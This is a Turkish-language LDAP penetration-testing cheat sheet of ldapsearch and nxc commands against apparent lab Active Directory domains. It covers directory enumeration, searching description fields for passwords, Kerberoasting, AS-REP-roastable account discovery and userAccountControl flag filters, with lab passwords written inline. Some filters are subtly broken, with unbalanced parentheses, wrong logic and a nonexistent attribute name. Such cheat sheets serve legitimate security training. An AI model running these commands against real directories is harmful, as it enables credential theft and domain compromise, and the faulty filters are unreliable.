# LDAP Sızma Testi Yol Haritası

## ldapsearch

---

### RootDSE
```bash
ldapsearch -x -H ldap://DC-IP/ -s base
```

### Adlandırma Bağlamları (Naming Contexts)
```bash
ldapsearch -x -H ldap://DC-IP/ -s base namingcontexts
```

### SASL Mekanizmaları
```bash
ldapsearch -x -H ldap://DC-IP/ -s base supportedsaslmechanisms
```

### Şema Bilgileri
```bash
ldapsearch -x -H ldap://192.168.0.239 -s base subschemaSubentry
```

### Nesneler (Objects)
```bash
ldapsearch -x -H ldap://192.168.0.239 -D "Administrator@warzone.oxsium.local" -w "sako2005!" -b "DC=warzone,DC=oxsium,DC=local" "(objectClass=*)"
ldapsearch -x -H ldap://192.168.0.239 -D "Administrator@warzone.oxsium.local" -w "sako2005!" -b "DC=warzone,DC=oxsium,DC=local" "(objectClass=user)"
ldapsearch -x -H ldap://192.168.0.239 -D "Administrator@warzone.oxsium.local" -w 'sako2005!' -b "DC=warzone,DC=oxsium,DC=local" '(&(objectClass=user)(samaccountname=Administrator))'

ldapsearch -x -H ldap://192.168.0.239 -D "Administrator@warzone.oxsium.local" -w "sako2005!" -b "DC=warzone,DC=oxsium,DC=local" "(objectClass=group)"
ldapsearch -x -H ldap://192.168.0.239 -D "Administrator@warzone.oxsium.local" -w "sako2005!" -b "DC=warzone,DC=oxsium,DC=local" "(objectClass=computer)"
ldapsearch -x -H ldap://192.168.0.239 -D "Administrator@warzone.oxsium.local" -w "sako2005!" -b "DC=warzone,DC=oxsium,DC=local" "(objectClass=organizationalunit)"
ldapsearch -x -H ldap://192.168.0.239 -D "Administrator@warzone.oxsium.local" -w "sako2005!" -b "DC=warzone,DC=oxsium,DC=local" "(objectClass=grouppolicycontainer)"
```

### Kimlik Bilgisi Arama (Credential Hunting)
```bash
# Açıklama (Description) Alanında Parola Arama
ldapsearch -x -H ldap://DC-IP -D "Administrator@warzone.oxsium.local" -w 'sako2005!' -b "DC=warzone,DC=oxsium,DC=local" "(&(objectclass=user)(description=*pass*)(description=*psw*)(description=*plain*)"

# Kerberoasting
ldapsearch -x -H ldap://DC-IP -D "Administrator@warzone.oxsium.local" -w 'sako2005!' -b "DC=warzone,DC=oxsium,DC=local" "(&(objectClass=user)(servicePrincipalName=*))" sAMAccountName servicePrincipalName

# Ön Kimlik Doğrulama Gerektirmeyen Hesaplar (AS-REP Roasting)
ldapsearch -x -H ldap://DC-IP -D "Administrator@warzone.oxsium.local" -w 'sako2005!' -b "DC=warzone,DC=oxsium,DC=local" "(&(objectClass=user)(useraccountcontrol:1.2.840.113556.1.4.803:=4194304))"
```

### İstismar (Exploitation)
```bash
nxc ldap 10.129.18.236 fluffy.htb -u j.fleischman -p J0elTHEM4n1990! --kerberoasting output.txt
```

### LDAP_MATCHING_RULE_BIT_AND
```bash
ldapsearch -x -H ldap://DC-IP -D "Administrator@warzone.oxsium.local" -w 'sako2005!'  -b "DC=warzone,DC=oxsium,DC=local" "(useraccountcontrol:1.2.840.113556.1.4.803:=X)" samaccountcontrol objectsid

X = 2          | ACCOUNTDISABLE "(useraccountcontrol:1.2.840.113556.1.4.803:=X)"
X = 2          | ACCOUNTENABLE "(!(useraccountcontrol:1.2.840.113556.1.4.803:=2)"
X = 16         | LOCKOUT
X = 32         | PASSWD_NOT_REQD
X = 64         | PASSWD_CANT_CHANGE
X = 8192       | Domain Controller
X = 65536	     | DONT_EXPIRE_PASSWORD
X = 524288	   | TRUSTED_FOR_DELEGATION
X = 4194304    | PRE_NOT_AUTHENTICATION 
X = 16777216   | TRUSTED_TO_AUTH_FOR_DELEGATION
```



